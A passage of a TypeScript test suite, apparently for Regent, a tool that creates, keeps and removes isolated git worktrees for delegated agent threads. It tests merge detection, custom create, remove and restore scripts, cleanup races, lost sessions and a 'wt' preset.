        gitIn(fixture.alpha, "push", "-q", "origin", "--delete", "impl");
        gitIn(fixture.alpha, "fetch", "-q", "--prune", "origin");

        yield* fixture.world.regent.archive(settled.threadId);
        expect(yield* fixture.regent.settled(settled.threadId)).toMatchObject({ state: "removed" });
        expect(NodeFS.existsSync(settled.path)).toBe(false);
        expect(branches(fixture.alpha)).toEqual(["main"]);
        yield* fixture.world.drain();
        const kept = (yield* fixture.world.regent.attention(true)).filter(
          (item) => item.kind === "workspace-kept",
        );
        expect(kept).toEqual([]);
      }).pipe(Effect.scoped),
  );

  it.effect(
    "counts a branch squash-merged after the base moved on with other files as merged (merge-tree)",
    () =>
      Effect.gen(function* () {
        const fixture = yield* setupDelegate({ git: true });
        const { settled } = yield* delegateIsolated(fixture, { name: "impl" });
        commitFile(settled.path, "feature.txt", "feature\n");
        commitFile(fixture.alpha, "other.txt", "landed first\n");
        squashMerge(fixture.alpha, "impl");
        commitFile(fixture.alpha, "later.txt", "landed after\n");

        yield* fixture.world.regent.archive(settled.threadId);
        expect(yield* fixture.regent.settled(settled.threadId)).toMatchObject({ state: "removed" });
        expect(branches(fixture.alpha)).toEqual(["main"]);
      }).pipe(Effect.scoped),
  );

  it.effect(
    "counts a branch squash-merged before the base changed the same lines again as merged (patch-id)",
    () =>
      Effect.gen(function* () {
        const fixture = yield* setupDelegate({ git: true });
        const { settled } = yield* delegateIsolated(fixture, { name: "impl" });
        commitFile(settled.path, "README.md", "hello, feature\n");
        squashMerge(fixture.alpha, "impl");
        commitFile(fixture.alpha, "README.md", "hello, feature, revised\n");

        yield* fixture.world.regent.archive(settled.threadId);
        expect(yield* fixture.regent.settled(settled.threadId)).toMatchObject({ state: "removed" });
        expect(branches(fixture.alpha)).toEqual(["main"]);
      }).pipe(Effect.scoped),
  );

  it.effect(
    "keeps a branch whose commits the base doesn't contain, after the base moved on and squash-merged other work",
    () =>
      Effect.gen(function* () {
        const fixture = yield* setupDelegate({ git: true });
        const { settled } = yield* delegateIsolated(fixture, { name: "impl" });
        commitFile(settled.path, "feature.txt", "feature\n");
        squashMerge(fixture.alpha, "impl");
        commitFile(settled.path, "follow-up.txt", "not merged\n");
        commitFile(fixture.alpha, "other.txt", "landed after\n");

        yield* fixture.world.regent.archive(settled.threadId);
        const kept = yield* fixture.regent.settled(settled.threadId);
        expect(kept).toMatchObject({ state: "kept" });
        expect(kept.reason).toContain("its branch impl is neither merged nor pushed");
        expect(NodeFS.existsSync(settled.path)).toBe(true);
      }).pipe(Effect.scoped),
  );

  it.effect(
    "keeps a branch whose non-UTF-8 change differs from the base's change to the same line",
    () =>
      Effect.gen(function* () {
        const fixture = yield* setupDelegate({ git: true });
        const { settled } = yield* delegateIsolated(fixture, { name: "impl" });
        // Decoded as UTF-8, both bytes become U+FFFD and the patch-ids would match.
        commitFile(settled.path, "README.md", Buffer.from([0xfe, 0x0a]));
        commitFile(fixture.alpha, "README.md", Buffer.from([0xff, 0x0a]));

        yield* fixture.world.regent.archive(settled.threadId);
        expect(yield* fixture.regent.settled(settled.threadId)).toMatchObject({ state: "kept" });
        expect(branches(fixture.alpha)).toEqual(["impl", "main"]);
      }).pipe(Effect.scoped),
  );

  it.effect("workspace rm without --force deletes a branch squash-merged after archive", () =>
    Effect.gen(function* () {
      const fixture = yield* setupDelegate({ git: true });
      const { settled } = yield* delegateIsolated(fixture, { name: "impl" });
      commitFile(settled.path, "feature.txt", "feature\n");
      yield* fixture.world.regent.archive(settled.threadId);
      expect(yield* fixture.regent.settled(settled.threadId)).toMatchObject({ state: "kept" });

      squashMerge(fixture.alpha, "impl");
      yield* fixture.regent.removeWorkspace(settled.threadId);
      expect(yield* fixture.regent.settled(settled.threadId)).toMatchObject({ state: "removed" });
      expect(NodeFS.existsSync(settled.path)).toBe(false);
      expect(branches(fixture.alpha)).toEqual(["main"]);
    }).pipe(Effect.scoped),
  );

  it.effect("archiving a parent cleans up its isolated child's workspace in the cascade", () =>
    Effect.gen(function* () {
      const fixture = yield* setupDelegate({ git: true });
      const lead = (yield* fixture.world.verbs.human.create({
        where: { project: "alpha" },
        name: "lead",
      })).thread;
      const started = yield* startDelegate(
        fixture.world,
        { task: "Go.", name: "impl", isolation: "isolated" },
        lead.id,
      );
      const settled = yield* fixture.regent.settled(started.thread.id);
      expect(settled.state).toBe("ready");
      NodeFS.writeFileSync(NodePath.join(settled.path, "unsaved.txt"), "x\n");
      const archived = yield* fixture.world.regent.archive(lead.id);
      expect(archived.archived.map((thread) => thread.name)).toEqual(["impl", "lead"]);
      const kept = yield* fixture.regent.settled(started.thread.id);
      expect(kept.state).toBe("kept");
      expect(kept.reason).toContain("unsaved.txt");
    }).pipe(Effect.scoped),
  );

  it.effect("never removes a shared workspace, and workspace rm refuses one", () =>
    Effect.gen(function* () {
      const fixture = yield* setupDelegate({ git: true });
      const result = yield* startDelegate(fixture.world, { task: "Share." });
      expect(result.workspace).toMatchObject({ isolation: "shared", state: "ready" });
      yield* fixture.world.regent.archive(result.thread.id);
      expect(NodeFS.existsSync(fixture.alpha)).toBe(true);
      const refused = yield* rejected(fixture.regent.removeWorkspace(result.thread.id));
      expect(refused.error.message).toContain("shared workspace");
    }).pipe(Effect.scoped),
  );

  it.effect("workspace rm refuses a live Thread's workspace", () =>
    Effect.gen(function* () {
      const fixture = yield* setupDelegate({ git: true });
      const { settled } = yield* delegateIsolated(fixture, { name: "impl" });
      const refused = yield* rejected(fixture.regent.removeWorkspace(settled.threadId));
      expect(refused.error.message).toContain("Archive it first");
      expect(NodeFS.existsSync(settled.path)).toBe(true);
    }).pipe(Effect.scoped),
  );
});

describe("the command provider", () => {
  /** A create command that makes its worktree beside the suggested path, logging its env. */
  const commandProject = (bin: string, create: string) =>
    `workspace_provider = "command"\n[workspace]\ncreate = "${create}"\nremove = "sh ${script(
      bin,
      "remove.sh",
      'echo "$REGENT_WORKSPACE_PATH $REGENT_WORKSPACE_BRANCH" >> "$(dirname "$0")/removed.log"\ngit -C "$REGENT_PROJECT_ROOT" worktree remove "$REGENT_WORKSPACE_PATH"',
    )}"\n`;

  it.effect(
    "runs the user's create with the env contract, takes the last stdout line as the path, and removes with their remove",
    () =>
      Effect.gen(function* () {
        const bin = yield* tempStateDir;
        const create = script(
          bin,
          "create.sh",
          [
            'env | grep "^REGENT_" | sort > "$(dirname "$0")/env.log"',
            'target="$REGENT_WORKSPACE_SUGGESTED_PATH-custom"',
            'git -C "$REGENT_PROJECT_ROOT" worktree add -q -b "$REGENT_WORKSPACE_BRANCH" "$target" "$REGENT_WORKSPACE_BASE" >&2',
            'echo "some chatter"',
            'echo "$target"',
          ].join("\n"),
        );
        const fixture = yield* setupDelegate({
          git: true,
          project: commandProject(bin, `sh ${create}`),
        });
        const { started, settled } = yield* delegateIsolated(fixture, { name: "impl" });
        const suggested = NodePath.join(real(NodePath.dirname(fixture.alpha)), "alpha.impl");
        expect(started.workspace).toMatchObject({ provider: "command", state: "creating" });
        expect(settled).toMatchObject({ state: "ready", path: `${suggested}-custom` });
        const env = NodeFS.readFileSync(NodePath.join(bin, "env.log"), "utf8");
        const alpha = real(fixture.alpha);
        const head = gitIn(alpha, "rev-parse", "HEAD");
        expect(env).toContain(`REGENT_PROJECT_ROOT=${alpha}\n`);
        expect(env).toContain(`REGENT_WORKSPACE_BRANCH=impl\n`);
        expect(env).toContain(`REGENT_WORKSPACE_BASE=${head}\n`);
        expect(env).toContain(`REGENT_WORKSPACE_REPOS=${alpha}\n`);
        expect(env).toContain(`REGENT_WORKSPACE_THREAD=impl\n`);
        expect(env).toContain(`REGENT_WORKSPACE_SUGGESTED_PATH=${suggested}\n`);
        const childProcess = yield* fixture.world.processOf(fixture.world.pi, settled.threadId);
        expect(childProcess.prompts).toHaveLength(1);
        expect(childProcess.spec.cwd).toBe(`${suggested}-custom`);

        yield* fixture.world.regent.archive(settled.threadId);
        expect(yield* fixture.regent.settled(settled.threadId)).toMatchObject({ state: "removed" });
        expect(NodeFS.readFileSync(NodePath.join(bin, "removed.log"), "utf8")).toBe(
          `${suggested}-custom impl\n`,
        );
        // Merged, so regent deletes the branch the command left.
        expect(branches(fixture.alpha)).toEqual(["main"]);
      }).pipe(Effect.scoped),
  );

  it.effect(
    "a failing create fails the delegate with its stderr tail, rolls back, and leaves no Thread",
    () =>
      Effect.gen(function* () {
        const bin = yield* tempStateDir;
        const create = script(
          bin,
          "create.sh",
          [
            'git -C "$REGENT_PROJECT_ROOT" worktree add -q -b "$REGENT_WORKSPACE_BRANCH" "$REGENT_WORKSPACE_SUGGESTED_PATH" "$REGENT_WORKSPACE_BASE" >&2',
            "echo 'disk quota exceeded' >&2",
            "exit 3",
          ].join("\n"),
        );
        const fixture = yield* setupDelegate({
          git: true,
          project: commandProject(bin, `sh ${create}`),
        });
        const parent = yield* piParent(fixture);
        const reply = yield* parent.link.delegate({
          task: "Go.",
          name: "impl",
          isolation: "isolated",
        });
        expect(reply.isError).toBe(true);
        expect(reply.text).toContain("regent_delegate failed, and no child was created");
        expect(reply.text).toContain("exited with code 3: disk quota exceeded");
        expect((yield* fixture.regent.list()).map((thread) => thread.name)).toEqual(["lead"]);
        // Rolled back: no worktree, no branch.
        expect(gitIn(fixture.alpha, "worktree", "list").split("\n")).toHaveLength(1);
        expect(branches(fixture.alpha)).toEqual(["main"]);
        // The Request ended without waking the parent.
        const [request] = yield* fixture.regent.requests(true);
        expect(request).toMatchObject({ state: "failed" });
        expect(parent.process.prompts).toHaveLength(1);
        // The name is free again.
        const again = (yield* fixture.world.verbs.human.create({
          where: { project: "alpha" },
          name: "impl",
        })).thread;
        expect(again.name).toBe("impl");
      }).pipe(Effect.scoped),
  );

  it.effect("a printed path that holds no worktree on the branch fails verification", () =>
    Effect.gen(function* () {
      const bin = yield* tempStateDir;
      const create = script(
        bin,
        "create.sh",
        'mkdir -p "$REGENT_WORKSPACE_SUGGESTED_PATH" && echo "$REGENT_WORKSPACE_SUGGESTED_PATH"',
      );
      const fixture = yield* setupDelegate({
        git: true,
        project: commandProject(bin, `sh ${create}`),
      });
      const { settled } = yield* delegateIsolated(fixture, { name: "impl" });
      expect(settled.state).toBe("failed");
      expect(settled.reason).toContain("has no git worktree on impl there");
      const shown = yield* fixture.regent.show(settled.threadId);
      expect(shown.archivedAt).not.toBeNull();
    }).pipe(Effect.scoped),
  );

  it.effect("a create command past its timeout is killed and fails the delegate", () =>
    Effect.gen(function* () {
      const bin = yield* tempStateDir;
      const create = script(bin, "create.sh", "sleep 30");
      const fixture = yield* setupDelegate({
        git: true,
        project: commandProject(bin, `sh ${create}`),
        workspaces: { timeoutMs: 200 },
      });
      const { settled } = yield* delegateIsolated(fixture, { name: "impl" });
      expect(settled.state).toBe("failed");
      expect(settled.reason).toContain("timed out");
    }).pipe(Effect.scoped),
  );
});

describe("cleanup races and checks", () => {
  it.effect("a child archived while its workspace is being made has it removed once made", () =>
    Effect.gen(function* () {
      const bin = yield* tempStateDir;
      const made = NodePath.join(bin, "made");
      const release = NodePath.join(bin, "release");
      const create = script(
        bin,
        "create.sh",
        [
          'git -C "$REGENT_PROJECT_ROOT" worktree add -q -b "$REGENT_WORKSPACE_BRANCH" "$REGENT_WORKSPACE_SUGGESTED_PATH" "$REGENT_WORKSPACE_BASE" >&2',
          `touch ${made}`,
          `while [ ! -e ${release} ]; do sleep 0.05; done`,
          'echo "$REGENT_WORKSPACE_SUGGESTED_PATH"',
        ].join("\n"),
      );
      const fixture = yield* setupDelegate({
        git: true,
        project: `workspace_provider = "command"\n[workspace]\ncreate = "sh ${create}"\nremove = "git -C \\"$REGENT_PROJECT_ROOT\\" worktree remove \\"$REGENT_WORKSPACE_PATH\\""\n`,
      });
      const started = yield* startDelegate(fixture.world, {
        task: "Go.",
        name: "impl",
        isolation: "isolated",
      });
      // The create script holds the workspace's effect until `release`, so a drain would hang.
      yield* waitOutsideDaemon("the create script has made the worktree", () =>
        NodeFS.existsSync(made),
      );
      yield* fixture.world.regent.archive(started.thread.id);
      NodeFS.writeFileSync(release, "");
      const settled = yield* fixture.regent.settled(started.thread.id);
      expect(settled.state).toBe("removed");
      expect(NodeFS.existsSync(started.workspace.path)).toBe(false);
      expect(branches(fixture.alpha)).toEqual(["main"]);
    }).pipe(Effect.scoped),
  );

  it.effect(
    "workspace rm without --force keeps a dirty workspace even when the remove command would not refuse",
    () =>
      Effect.gen(function* () {
        const bin = yield* tempStateDir;
        const create = script(
          bin,
          "create.sh",
          'git -C "$REGENT_PROJECT_ROOT" worktree add -q -b "$REGENT_WORKSPACE_BRANCH" "$REGENT_WORKSPACE_SUGGESTED_PATH" "$REGENT_WORKSPACE_BASE" >&2 && echo "$REGENT_WORKSPACE_SUGGESTED_PATH"',
        );
        const remove = script(
          bin,
          "remove.sh",
          'rm -rf "$REGENT_WORKSPACE_PATH" && git -C "$REGENT_PROJECT_ROOT" worktree prune',
        );
        const fixture = yield* setupDelegate({
          git: true,
          project: `workspace_provider = "command"\n[workspace]\ncreate = "sh ${create}"\nremove = "sh ${remove}"\n`,
        });
        const { settled } = yield* delegateIsolated(fixture, { name: "impl" });
        NodeFS.writeFileSync(NodePath.join(settled.path, "unsaved.txt"), "x\n");
        yield* fixture.world.regent.archive(settled.threadId);
        expect((yield* fixture.regent.settled(settled.threadId)).state).toBe("kept");
        yield* fixture.regent.removeWorkspace(settled.threadId);
        const kept = yield* fixture.regent.settled(settled.threadId);
        expect(kept.state).toBe("kept");
        expect(kept.reason).toContain("unsaved.txt");
        expect(NodeFS.existsSync(NodePath.join(settled.path, "unsaved.txt"))).toBe(true);
      }).pipe(Effect.scoped),
  );

  it.effect(
    "regent unarchive runs restore in the workspace it made again; if restore fails, it takes the workspace back and stays archived (#584)",
    () =>
      Effect.gen(function* () {
        const bin = yield* tempStateDir;
        const create = script(
          bin,
          "create.sh",
          'git -C "$REGENT_PROJECT_ROOT" worktree add -q -b "$REGENT_WORKSPACE_BRANCH" "$REGENT_WORKSPACE_SUGGESTED_PATH" "$REGENT_WORKSPACE_BASE" >&2 && echo "$REGENT_WORKSPACE_SUGGESTED_PATH"',
        );
        const remove = script(bin, "remove.sh", 'git worktree remove "$REGENT_WORKSPACE_PATH"');
        const failFlag = NodePath.join(bin, "fail");
        const restore = script(
          bin,
          "restore.sh",
          [
            `if [ -e ${failFlag} ]; then echo "no network" >&2; exit 3; fi`,
            "touch installed.txt",
            `env | grep -E '^REGENT_(PROJECT|WORKSPACE)_' | sort > ${NodePath.join(bin, "env.txt")}`,
          ].join("\n"),
        );
        const fixture = yield* setupDelegate({
          git: true,
          project: `workspace_provider = "command"\n[workspace]\ncreate = "sh ${create}"\nremove = "sh ${remove}"\nrestore = "sh ${restore}"\n`,
        });
        const { settled } = yield* delegateIsolated(fixture, { name: "impl" });
        const path = settled.path;
        yield* fixture.world.regent.archive(settled.threadId);
        expect((yield* fixture.regent.settled(settled.threadId)).state).toBe("removed");

        NodeFS.writeFileSync(failFlag, "");
        const failed = yield* Effect.flip(
          fixture.world.verbs.human.unarchive({ thread: { ref: settled.threadId } }),
        );
        expect(failed.message).toContain(
          "The workspace restore command exited with code 3: no network",
        );
        expect(NodeFS.existsSync(path)).toBe(false);
        expect((yield* fixture.regent.show(settled.threadId)).archivedAt).not.toBeNull();

        NodeFS.rmSync(failFlag);
        const { workspaceRestored } = yield* fixture.world.verbs.human.unarchive({
          thread: { ref: settled.threadId },
        });
        expect(workspaceRestored).toBe(true);
        expect(NodeFS.existsSync(NodePath.join(path, "installed.txt"))).toBe(true);
        expect(NodeFS.readFileSync(NodePath.join(bin, "env.txt"), "utf8")).toBe(
          [
            `REGENT_PROJECT_ROOT=${real(fixture.alpha)}`,
            "REGENT_WORKSPACE_BRANCH=impl",
            `REGENT_WORKSPACE_PATH=${path}`,
            `REGENT_WORKSPACE_REPOS=${real(fixture.alpha)}`,
            "REGENT_WORKSPACE_THREAD=impl",
            "",
          ].join("\n"),
        );
      }).pipe(Effect.scoped),
  );

  it.effect("project rm waits while a kept workspace needs the project's remove command", () =>
    Effect.gen(function* () {
      const bin = yield* tempStateDir;
      const create = script(
        bin,
        "create.sh",
        'git -C "$REGENT_PROJECT_ROOT" worktree add -q -b "$REGENT_WORKSPACE_BRANCH" "$REGENT_WORKSPACE_SUGGESTED_PATH" "$REGENT_WORKSPACE_BASE" >&2 && echo "$REGENT_WORKSPACE_SUGGESTED_PATH"',
      );
      const remove = script(bin, "remove.sh", 'rm -rf "$REGENT_WORKSPACE_PATH"');
      const fixture = yield* setupDelegate({
        git: true,
        project: `workspace_provider = "command"\n[workspace]\ncreate = "sh ${create}"\nremove = "sh ${remove}"\n`,
      });
      const { settled } = yield* delegateIsolated(fixture, { name: "impl" });
      NodeFS.writeFileSync(NodePath.join(settled.path, "unsaved.txt"), "x\n");
      yield* fixture.world.regent.archive(settled.threadId);
      expect((yield* fixture.regent.settled(settled.threadId)).state).toBe("kept");
      const { run } = makeCli(fixture.world);
      const file = NodePath.join(fixture.world.configDir, "projects", "alpha.toml");

      expect((yield* run(["project", "rm", "alpha"])).stderr).toBe(
        `regent: Archived impl of project alpha kept an isolated workspace that only ${file}'s remove command can remove. Remove it first, with \`regent workspace rm alpha:<thread>\`.\n`,
      );
      expect(NodeFS.existsSync(file)).toBe(true);
    }).pipe(Effect.scoped),
  );
});

describe("an attach while the workspace is being made (#581)", () => {
  /**
   * An isolated child of the user's delegate whose create script holds its workspace until the
   * test releases it, then makes it at a path other than the suggested one, or fails.
   */
  const heldChild = (options: { readonly fails?: boolean; readonly harness?: "codex" } = {}) =>
    Effect.gen(function* () {
      const bin = yield* tempStateDir;
      const made = NodePath.join(bin, "made");
      const release = NodePath.join(bin, "release");
      const create = script(
        bin,
        "create.sh",
        [
          `touch ${made}`,
          `while [ ! -e ${release} ]; do sleep 0.05; done`,
          ...(options.fails === true
            ? ["echo 'disk quota exceeded' >&2", "exit 3"]
            : [
                'target="$REGENT_WORKSPACE_SUGGESTED_PATH-custom"',
                'git -C "$REGENT_PROJECT_ROOT" worktree add -q -b "$REGENT_WORKSPACE_BRANCH" "$target" "$REGENT_WORKSPACE_BASE" >&2',
                'echo "$target"',
              ]),
        ].join("\n"),
      );
      const fixture = yield* setupDelegate({
        git: true,
        project: `workspace_provider = "command"\n[workspace]\ncreate = "sh ${create}"\nremove = "git -C \\"$REGENT_PROJECT_ROOT\\" worktree remove \\"$REGENT_WORKSPACE_PATH\\""\n`,
      });
      const started = yield* startDelegate(fixture.world, {
        task: "Fix the parser.",
        name: "impl",
        isolation: "isolated",
        ...(options.harness === "codex"
          ? { overrides: { harness: "codex", model: "gpt-6-luna", effort: "low" } }
          : {}),
      });
      // The create script holds the workspace's effect until `release`, so a drain would hang.
      yield* waitOutsideDaemon("the create script has started", () => NodeFS.existsSync(made));
      return {
        fixture,
        childId: started.thread.id,
        path: `${started.workspace.path}-custom`,
        release: () => NodeFS.writeFileSync(release, ""),
      };
    });

  it.effect("waits for the workspace, then opens the TUI in it and births the Thread there", () =>
    Effect.gen(function* () {
      const { fixture, childId, path, release } = yield* heldChild();
      const { attached } = yield* fixture.world.verbs.human.attach({ thread: { ref: childId } });
      expect(attached.outcome).toBe("attaching");
      // No pane opens on a directory not yet made.
      yield* fixture.world.drain({ held: 1 });
      expect(fixture.world.layout.opens).toEqual([]);

      release();
      expect(yield* fixture.regent.settled(childId)).toMatchObject({ state: "ready", path });
      yield* fixture.world.layout.opened(1);
      expect(fixture.world.layout.opens[0]!.request).toMatchObject({
        thread: { id: childId },
        cwd: path,
      });
      const claimed = yield* claimHere(fixture.world.client, childId, { block: "block:test" });
      expect(claimed._tag).toBe("Claimed");
      if (claimed._tag !== "Claimed") return;
      expect(claimed.launch.cwd).toBe(path);
      // Born in its TUI, in the workspace: no headless process ran its Request.
      const shown = yield* fixture.regent.show(childId);
      expect(shown.workspace).toMatchObject({ state: "ready", path });
      expect(shown.session.current).not.toBeNull();
      expect(fixture.world.pi.processes.filter((p) => p.spec.threadId === childId)).toEqual([]);
    }).pipe(Effect.scoped),
  );

  it.effect("starts a Codex Thread's shared process in the workspace once it is made", () =>
    Effect.gen(function* () {
      const { fixture, childId, path, release } = yield* heldChild({ harness: "codex" });
      yield* fixture.world.verbs.human.attach({ thread: { ref: childId } });
      yield* fixture.world.drain({ held: 1 });
      expect(fixture.world.codex.processes).toEqual([]);
      expect(fixture.world.layout.opens).toEqual([]);

      release();
      expect(yield* fixture.regent.settled(childId)).toMatchObject({ state: "ready", path });
      yield* fixture.world.layout.opened(1);
      expect(fixture.world.layout.opens[0]!.request.cwd).toBe(path);
      expect(fixture.world.codex.processes.map((p) => p.spec.cwd)).toEqual([path]);
    }).pipe(Effect.scoped),
  );

  it.effect("ends the attach at a detach, and the workspace is still made", () =>
    Effect.gen(function* () {
      const { fixture, childId, path, release } = yield* heldChild();
      yield* fixture.world.verbs.human.attach({ thread: { ref: childId } });
      const { detached } = yield* fixture.world.verbs.human.detach({ thread: { ref: childId } });
      expect(detached.outcome).toBe("closing");
      expect((yield* fixture.regent.show(childId)).attach).toBeNull();

      release();
      expect(yield* fixture.regent.settled(childId)).toMatchObject({ state: "ready", path });
      yield* fixture.world.drain();
      expect(fixture.world.layout.opens).toEqual([]);
      // Headless again: the Request runs in the workspace.
      const process = yield* fixture.world.processOf(fixture.world.pi, childId);
      expect(process.spec.cwd).toBe(path);
    }).pipe(Effect.scoped),
  );

  it.effect("ends the attach at an archive, which removes the workspace once made", () =>
    Effect.gen(function* () {
      const { fixture, childId, path, release } = yield* heldChild();
      yield* fixture.world.verbs.human.attach({ thread: { ref: childId } });
      yield* fixture.world.verbs.human.archive({ thread: { ref: childId } });
      expect((yield* fixture.regent.show(childId)).archivedAt).not.toBeNull();

      release();
      expect((yield* fixture.regent.settled(childId)).state).toBe("removed");
      yield* fixture.world.drain();
      expect(fixture.world.layout.opens).toEqual([]);
      expect(NodeFS.existsSync(path)).toBe(false);
    }).pipe(Effect.scoped),
  );

  it.effect("ends the attach, with no pane opened, when the workspace cannot be made", () =>
    Effect.gen(function* () {
      const { fixture, childId, release } = yield* heldChild({ fails: true });
      yield* fixture.world.verbs.human.attach({ thread: { ref: childId } });
      release();
      expect((yield* fixture.regent.settled(childId)).state).toBe("failed");
      yield* fixture.world.drain();
      const shown = yield* fixture.regent.show(childId);
      expect(shown.archivedAt).not.toBeNull();
      expect(shown.attach).toBeNull();
      expect(fixture.world.layout.opens).toEqual([]);
      const items = yield* fixture.world.regent.attention(true);
      expect(items.find((item) => item.kind === "attach-failed")).toMatchObject({
        summary: expect.stringContaining("its workspace could not be made"),
      });
    }).pipe(Effect.scoped),
  );
});

describe("a session lost while it may be live (#326)", () => {
  // A delegate's Request Message is read by its child's first turn, and only a session with turns
  // can be lost, so the Message is in a lost delivery only when the child ran a turn first. Here
  // the user messages an isolated child while its workspace is being made: their Message is queued
  // before the Request is sent, so it reaches the child first.
  it.effect(
    "fails the Request, and its Message with it, when the Message was being delivered",
    () =>
      Effect.gen(function* () {
        const bin = yield* tempStateDir;
        const made = NodePath.join(bin, "made");
        const release = NodePath.join(bin, "release");
        const create = script(
          bin,
          "create.sh",
          [
            'git -C "$REGENT_PROJECT_ROOT" worktree add -q -b "$REGENT_WORKSPACE_BRANCH" "$REGENT_WORKSPACE_SUGGESTED_PATH" "$REGENT_WORKSPACE_BASE" >&2',
            `touch ${made}`,
            `while [ ! -e ${release} ]; do sleep 0.05; done`,
            'echo "$REGENT_WORKSPACE_SUGGESTED_PATH"',
          ].join("\n"),
        );
        const fixture = yield* setupDelegate({
          git: true,
          project: `workspace_provider = "command"\n[workspace]\ncreate = "sh ${create}"\nremove = "git -C \\"$REGENT_PROJECT_ROOT\\" worktree remove \\"$REGENT_WORKSPACE_PATH\\""\n`,
        });
        const started = yield* startDelegate(fixture.world, {
          task: "Fix the parser.",
          name: "impl",
          isolation: "isolated",
        });
        const childId = started.thread.id;
        // The create script holds the workspace's effect until `release`, so a drain would hang.
        yield* waitOutsideDaemon("the create script has made the worktree", () =>
          NodeFS.existsSync(made),
        );
        yield* fixture.world.verbs.human.send({ to: { ref: childId }, body: "Look around first." });
        NodeFS.writeFileSync(release, "");
        expect((yield* fixture.regent.settled(childId)).state).toBe("ready");
        yield* fixture.world.drain();
        const processes = () =>
          fixture.world.pi.processes.filter((p) => p.spec.threadId === childId);
        const first = processes()[0]!;
        expect(first.prompts).toEqual(["Look around first."]);
        yield* piTurn(first, "Looked around.");
        yield* fixture.world.drain();
        // The Request went to pi after that turn, and pi died before it started a turn on it: its
        // Message goes back to the inbox, behind a session that has a turn.
        expect(first.prompts).toHaveLength(2);
        expect(first.prompts[1]).toContain("Fix the parser.");
        yield* first.exit(0);
        yield* first.released;
        yield* fixture.world.drain();
        fixture.world.pi.loseSession(first.sessionRef, yield* Clock.currentTimeMillis);

        // The next delivery carries the Request Message, and finds the session lost but written
        // just now, so it may be live: the Thread is held.
        yield* fixture.world.verbs.human.send({ to: { ref: childId }, body: "Carry on." });
        yield* fixture.world.drain();
        const held = yield* fixture.regent.show(childId);
        expect(held.session.held).toBe(true);
        expect(processes()).toHaveLength(1);
        const [request] = yield* fixture.regent.requests(true);
        expect(request).toMatchObject({ state: "failed" });
        expect(held.recentMessages.find((m) => m.body === "Fix the parser.")).toMatchObject({
          status: "failed",
          failure: expect.stringContaining("Its Request failed"),
        });

        // The user's word replaces the session, which is handed their Message and not the ended Request.
        yield* fixture.world.verbs.human.send({ to: { ref: childId }, body: "Start over." });
        yield* fixture.world.drain();
        expect(processes()).toHaveLength(2);
        const prompts = processes()[1]!.prompts.join("\n");
        expect(prompts).toContain("Start over.");
        expect(prompts).not.toContain("delegated this Request");
      }).pipe(Effect.scoped),
  );
});

describe("the wt preset", () => {
  it.effect(
    "creates with wt switch, reads wt's JSON path, and removes with wt remove by path (--force only when forced)",
    () =>
      Effect.gen(function* () {
        const bin = yield* tempStateDir;
        fakeWt(bin);
        // wt needs git 2.43 or newer, whatever git this machine has first on PATH.
        fakeGit(bin, "2.47.1");
        const fixture = yield* setupDelegate({
          git: true,
          project: '[workspace]\npreset = "wt"\n',
          workspaces: { commandEnv: { PATH: `${bin}:${TEST_PATH}` } },
        });
        const { settled } = yield* delegateIsolated(fixture, { name: "impl" });
        const path = NodePath.join(real(NodePath.dirname(fixture.alpha)), "wt", "alpha.impl");
        expect(settled).toMatchObject({ state: "ready", provider: "command", path });
        const head = gitIn(fixture.alpha, "rev-parse", "HEAD");
        NodeFS.writeFileSync(NodePath.join(path, "dirty.txt"), "x\n");
        yield* fixture.world.regent.archive(settled.threadId);
        expect((yield* fixture.regent.settled(settled.threadId)).state).toBe("kept");
        yield* fixture.regent.removeWorkspace(settled.threadId, true);
        expect((yield* fixture.regent.settled(settled.threadId)).state).toBe("removed");
        expect(NodeFS.readFileSync(NodePath.join(bin, "wt.log"), "utf8").split("\n")).toEqual([
          `switch --create impl --base ${head} --no-cd --yes --format json`,
          `remove ${path} --foreground --yes --force --no-delete-branch`,
          "",
        ]);
        expect(NodeFS.existsSync(path)).toBe(false);
        // Forced: neither wt nor Regent deletes the branch (#752).
        expect(branches(fixture.alpha)).toEqual(["impl", "main"]);
      }).pipe(Effect.scoped),
  );

  it.effect(
    "checks out an existing --branch with wt switch; wt remove keeps it, Regent deletes it once merged",
    () =>
      Effect.gen(function* () {
        const bin = yield* tempStateDir;
        fakeWt(bin);
        fakeGit(bin, "2.47.1");
        const fixture = yield* setupDelegate({
          git: true,
          project: '[workspace]\npreset = "wt"\n',
          workspaces: { commandEnv: { PATH: `${bin}:${TEST_PATH}` } },
        });
        gitIn(fixture.alpha, "branch", "feat/existing");
        const { settled } = yield* delegateIsolated(fixture, {
          name: "impl",
          branch: "feat/existing",
        });
        expect(settled).toMatchObject({ state: "ready", branch: "feat/existing" });
        // Clean and merged: wt removes the checkout and keeps the branch, which Regent then deletes.
        yield* fixture.world.regent.archive(settled.threadId);
        expect((yield* fixture.regent.settled(settled.threadId)).state).toBe("removed");
        expect(NodeFS.readFileSync(NodePath.join(bin, "wt.log"), "utf8").split("\n")).toEqual([
          "switch feat/existing --no-cd --yes --format json",
          `remove ${settled.path} --foreground --yes --no-delete-branch`,
          "",
        ]);
        expect(branches(fixture.alpha)).toEqual(["main"]);
      }).pipe(Effect.scoped),
  );

  it.effect("runs wt's creation hooks in a workspace regent unarchive made again (#584)", () =>
    Effect.gen(function* () {
      const bin = yield* tempStateDir;
      fakeWt(bin);
      fakeGit(bin, "2.47.1");
      const fixture = yield* setupDelegate({
        git: true,
        project: '[workspace]\npreset = "wt"\n',
        workspaces: { commandEnv: { PATH: `${bin}:${TEST_PATH}` } },
      });
      const { settled } = yield* delegateIsolated(fixture, { name: "impl" });
      // Clean and merged: the archive removes it.
      yield* fixture.world.regent.archive(settled.threadId);
      expect((yield* fixture.regent.settled(settled.threadId)).state).toBe("removed");

      const { workspaceRestored } = yield* fixture.world.verbs.human.unarchive({
        thread: { ref: settled.threadId },
      });
      expect(workspaceRestored).toBe(true);
      expect(gitIn(settled.path, "rev-parse", "--abbrev-ref", "HEAD")).toBe("impl");
      const log = NodeFS.readFileSync(NodePath.join(bin, "wt.log"), "utf8").split("\n");
      expect(log.slice(2)).toEqual([
        "hook pre-start --yes",
        real(settled.path),
        "hook post-start --yes",
        real(settled.path),
        "",
      ]);
    }).pipe(Effect.scoped),
  );

  it.effect("fails a create with a git older than 2.43 first on PATH, naming its version", () =>
    Effect.gen(function* () {
      const bin = yield* tempStateDir;
      script(bin, "wt", 'echo "$@" >> "$(dirname "$0")/wt.log"; exit 1');
      const git = fakeGit(bin, "2.39.5 (Apple Git-154)");
      const fixture = yield* setupDelegate({
        git: true,
        project: '[workspace]\npreset = "wt"\n',
